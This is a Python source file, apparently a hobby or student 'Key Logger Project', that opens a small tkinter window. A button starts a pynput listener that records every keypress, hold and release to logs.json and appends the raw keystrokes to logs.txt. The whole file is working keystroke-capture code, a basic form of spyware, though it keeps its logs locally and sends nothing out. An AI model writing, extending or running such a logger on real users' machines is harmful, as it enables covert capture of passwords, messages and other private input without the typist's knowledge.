import tkinter as tk
from tkinter import *
from pynput import keyboard
import json

root = tk.Tk()
root.geometry("250x300")
root.title("Key Logger Project")
root.configure(bg="lightgreen")

key_list = []
x = False
key_strokes=""

def update_txt_file(key):
    with open('logs.txt', 'w+') as key_stroke:
        key_stroke.write(key)

def normalize_key(key):
    try:
        return key.char
    except AttributeError:
        return str(key)

def update_json_file(key_list):
    with open('logs.json', '+wb') as key_log:
        key_list_bytes = json.dumps(key_list).encode()
        key_log.write(key_list_bytes)

def on_press(key):
    global x, key_list
    if x == False:
        key_list.append(
            {'Pressed': normalize_key(key)}
            
        )
        x = True
    if x == True:
        key_list.append(
            {'Held': normalize_key(key)}
            
        )
    update_json_file(key_list)

                
def on_release(key):
    global x, key_list,key_strokes
    key_list.append(
        {'Released': normalize_key(key)}

        
    )
    if x == True:
        x = False
    update_json_file(key_list)

    key_strokes=key_strokes+str(key)
    update_txt_file(str(key_strokes))
    

def butaction():

    print("[+] Running Key logger Successfully!\n[!] Saving the key logs in 'logs.json'")

    with keyboard.Listener(
         on_press=on_press,
         on_release=on_release) as listener:
         listener.join()


empty = Label(root, text=" ").grid(row=0, column=0)
empty = Label(root, text=" ").grid(row=1, column=0)
empty = Label(root, text=" ").grid(row=2, column=0)
empty= Label(root, text="Ket Logger", font='Verdana 11 bold').grid(row=3,column=2)
empty = Label(root, text=" ").grid(row=4, column=0)
empty = Label(root, text=" ").grid(row=5, column=0)
Button(root, text="Start Key Logger", command=butaction).grid(row=6,column=2)
root.mainloop()
